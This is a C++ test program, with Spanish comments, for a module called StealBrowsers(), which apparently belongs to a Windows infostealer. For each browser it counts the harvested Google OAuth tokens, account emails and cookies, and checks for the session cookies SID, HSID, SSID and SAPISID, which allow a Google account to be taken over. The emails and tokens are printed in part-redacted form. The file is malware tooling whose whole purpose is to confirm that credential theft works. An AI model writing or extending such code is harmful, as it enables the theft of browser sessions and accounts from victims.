#include <windows.h>
#include <iostream>
#include "../src/modules/browser.h"

int main() {
    SetConsoleOutputCP(CP_UTF8);
    BrowserOut brow = StealBrowsers();
    std::cout << brow.summary << "\n";
    std::cout << "TOTAL ngoogle=" << brow.ngoogle << " ngacc=" << brow.ngoogle_acc << " ngck=" << brow.ngoogle_ck << "\n";
    for (auto& b : brow.items) {
        // Cuenta cookies con host google (formato Netscape: [pref]host\t...) sin mostrar valores
        long nGoogleCk = 0, nCk = 0;
        bool hasSID = false, hasHSID = false, hasSAPISID = false, hasSSID = false;
        size_t p = 0;
        while (p < b.cookies.size()) {
            size_t eol = b.cookies.find('\n', p);
            std::string ln = b.cookies.substr(p, (eol == std::string::npos) ? eol : eol - p);
            if (!ln.empty() && ln[0] != '#') {
                nCk++;
                std::string body = ln;
                const char* kH = "#HttpOnly_";
                if (body.rfind(kH, 0) == 0) body = body.substr(10);
                size_t t1 = body.find('\t');
                std::string host = (t1 == std::string::npos) ? body : body.substr(0, t1);
                std::string hl;
                for (char c : host) hl += (char)tolower((unsigned char)c);
                if (hl.find("google") != std::string::npos) {
                    nGoogleCk++;
                    size_t last = body.rfind('\t');
                    std::string nm = (last == std::string::npos) ? "" : body.substr(body.rfind('\t', last - 1) + 1, last - body.rfind('\t', last - 1) - 1);
                    // nombre = campo 6: host,flag,path,sec,exp,name,val -> 2 tabs desde el final
                    size_t t6 = std::string::npos;
                    int tabs = 0;
                    for (size_t i = body.size(); i-- > 0;) {
                        if (body[i] == '\t' && ++tabs == 2) { t6 = i; break; }
                    }
                    std::string name = (t6 == std::string::npos) ? "" : body.substr(t6 + 1, body.rfind('\t') - t6 - 1);
                    if (name == "SID") hasSID = true;
                    else if (name == "HSID") hasHSID = true;
                    else if (name == "SAPISID") hasSAPISID = true;
                    else if (name == "SSID") hasSSID = true;
                }
            }
            if (eol == std::string::npos) break;
            p = eol + 1;
        }
        std::cout << "browser=[" << b.name << "] ngoogle=" << b.ngoogle
                  << " oauth_bytes=" << b.google_oauth.size()
                  << " gacc=" << b.ngoogle_acc << " acc_bytes=" << b.google_accounts.size()
                  << " cookies_total=" << nCk << " google_ck=" << nGoogleCk
                  << " SID=" << hasSID << " HSID=" << hasHSID
                  << " SSID=" << hasSSID << " SAPISID=" << hasSAPISID << "\n";
        // Emails redactados: dominio visible, usuario parcial
        {
            size_t q = 0;
            int shown = 0;
            while (q < b.google_accounts.size() && shown < 12) {
                size_t eol = b.google_accounts.find('\n', q);
                std::string ln = b.google_accounts.substr(q, (eol == std::string::npos) ? eol : eol - q);
                size_t eb = ln.find("] ");
                std::string head = (eb == std::string::npos) ? "" : ln.substr(0, eb + 2);
                std::string rest = (eb == std::string::npos) ? ln : ln.substr(eb + 2);
                size_t at = rest.find('@');
                if (at != std::string::npos) {
                    size_t sp = rest.find(' ', at);
                    std::string dom = (sp == std::string::npos) ? rest.substr(at) : rest.substr(at, sp - at);
                    std::string tail = (sp == std::string::npos) ? "" : rest.substr(sp);
                    std::cout << "  acc: " << head << "***" << dom << tail << "\n";
                    shown++;
                } else if (!ln.empty()) {
                    std::cout << "  acc: " << ln << "\n";
                    shown++;
                }
                if (eol == std::string::npos) break;
                q = eol + 1;
            }
        }
        // Muestra lineas redactadas: servicio + cuenta, sin el token completo
        size_t pos = 0;
        int shown = 0;
        while (pos < b.google_oauth.size() && shown < 5) {
            size_t eol = b.google_oauth.find('\n', pos);
            std::string ln = b.google_oauth.substr(pos, (eol == std::string::npos) ? eol : eol - pos);
            size_t last = ln.rfind(" | ");
            std::string red = (last == std::string::npos) ? ln : ln.substr(0, last) + " | <token len=" + std::to_string(ln.size() - last - 3) + " pref=" + ln.substr(last + 3, 6) + "...>";
            std::cout << "  " << red << "\n";
            shown++;
            if (eol == std::string::npos) break;
            pos = eol + 1;
        }
    }
    return 0;
}
